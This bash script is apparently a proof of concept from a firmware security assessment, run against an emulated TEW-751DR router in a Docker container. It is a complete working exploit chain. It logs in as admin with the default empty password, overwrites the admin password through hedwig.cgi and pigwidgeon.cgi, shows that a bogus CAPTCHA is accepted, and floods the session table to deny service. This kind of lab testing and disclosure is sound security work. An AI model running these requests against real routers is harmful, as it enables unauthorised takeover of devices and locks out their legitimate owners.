#!/bin/bash
# FIND-0005 (rescoped) full unauthenticated admin takeover chain:
#   default empty password -> session.cgi login -> hedwig stage -> pigwidgeon commit
# Plus FIND-0002 (CAPTCHA ignored) and FIND-0004 (session table exhaustion DoS).
# Run on fw106 host against tew751dr-k2. Evidence saved to /tmp/k2_findings/.
set -u
IP=$(docker inspect tew751dr-k2 --format '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}')
OUT=/tmp/k2_findings; mkdir -p $OUT
exec_in() { docker exec tew751dr-k2 sh -c "$1"; }
echo "[*] target: $IP"

echo "===== PHASE 1: login with DEFAULT EMPTY password (unauth -> admin) ====="
curl -s -m 15 -X POST http://$IP/session.cgi \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Cookie: uid=k2admin' \
  --data 'REPORT_METHOD=xml&ACTION=login_plaintext&USER=admin&PASSWD=&CAPTCHA=' | tee $OUT/p1_login_empty.txt
echo
exec_in 'echo -n "session group check: "; cat /var/session/c* 2>/dev/null | strings | grep -c k2admin'

echo "===== PHASE 2: hedwig stage + pigwidgeon commit (password -> K2PWNED666) ====="
GW=$(exec_in 'xmldbc -g /device/gw_name')
echo "[*] current gw_name=$GW"
cat > $OUT/p2_hedwig_body.xml <<EOF
<?xml version="1.0"?><postxml><module><service>DEVICE.ACCOUNT</service><device><gw_name>$GW</gw_name><account><seqno></seqno><max>2</max><count>1</count><entry><uid></uid><name>admin</name><usrid></usrid><password>K2PWNED666</password><group>0</group><description></description></entry></account><session><captcha>0</captcha></session></device></module></postxml>
EOF
echo "--- hedwig stage:"
curl -s -m 15 -X POST http://$IP/hedwig.cgi -H 'Content-Type: text/xml' -H 'Cookie: uid=k2admin' \
  --data-binary @$OUT/p2_hedwig_body.xml | tee $OUT/p2_hedwig_resp.txt
echo
echo "--- staged postxml valid flag:"
exec_in 'xmldbc -g /runtime/session/k2admin/postxml/module:1/valid'
echo "--- pigwidgeon SETCFG,ACTIVATE (uid=k2admin):"
curl -s -m 20 -X POST http://$IP/pigwidgeon.cgi \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Cookie: uid=k2admin' \
  --data 'ACTIONS=SETCFG,ACTIVATE' | tee $OUT/p2_pigwidgeon_resp.txt
echo
sleep 2
echo "--- post-commit password node:"
exec_in 'xmldbc -g /device/account/entry:1/password' | tee $OUT/p2_password_after.txt
echo "--- /var/passwd:"
exec_in 'cat /var/passwd' | tee $OUT/p2_varpasswd_after.txt

echo "===== PHASE 3: verify login with NEW password + wrong old empty fails ====="
curl -s -m 15 -X POST http://$IP/session.cgi \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Cookie: uid=k2verify' \
  --data 'REPORT_METHOD=xml&ACTION=login_plaintext&USER=admin&PASSWD=K2PWNED666&CAPTCHA=' | tee $OUT/p3_login_newpass.txt
echo
echo "--- old empty password now rejected?"
curl -s -m 15 -X POST http://$IP/session.cgi \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Cookie: uid=k2verify2' \
  --data 'REPORT_METHOD=xml&ACTION=login_plaintext&USER=admin&PASSWD=&CAPTCHA=' | tee $OUT/p3_login_empty_fail.txt
echo

echo "===== PHASE 4: CAPTCHA bypass (enable captcha, bogus captcha login) ====="
exec_in 'xmldbc -s /device/session/captcha 1'
exec_in 'echo -n "captcha now: "; xmldbc -g /device/session/captcha'
curl -s -m 15 -X POST http://$IP/session.cgi \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Cookie: uid=k2captest' \
  --data 'REPORT_METHOD=xml&ACTION=login_plaintext&USER=admin&PASSWD=K2PWNED666&CAPTCHA=ZZZZZ' | tee $OUT/p4_captcha_bypass.txt
echo
exec_in 'xmldbc -s /device/session/captcha 0'

echo "===== PHASE 5: session flood DoS (FIND-0004) ====="
exec_in 'rm -f /var/session/c* 2>/dev/null; ls /var/session/ | wc -l'
for i in $(seq 1 130); do
  curl -s -m 10 -X POST http://$IP/session.cgi -o /dev/null \
    -H 'Content-Type: application/x-www-form-urlencoded' -H "Cookie: uid=flood$i" \
    --data 'REPORT_METHOD=xml&ACTION=login_plaintext&USER=admin&PASSWD=WRONG&CAPTCHA=x'
done
echo -n "session files after flood: "
exec_in 'ls /var/session/ | wc -l' | tee $OUT/p5_flood_count.txt
echo "--- legit login after flood:"
curl -s -m 15 -X POST http://$IP/session.cgi \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Cookie: uid=k2legit' \
  --data 'REPORT_METHOD=xml&ACTION=login_plaintext&USER=admin&PASSWD=K2PWNED666&CAPTCHA=' | tee $OUT/p5_legit_after_flood.txt
echo

echo "===== CLEANUP: restore empty password, clear sessions ====="
exec_in 'rm -f /var/session/c*; xmldbc -s /device/account/entry:1/password ""; echo -n "restored password=["; xmldbc -g /device/account/entry:1/password; echo "]"'
echo "[*] DONE"
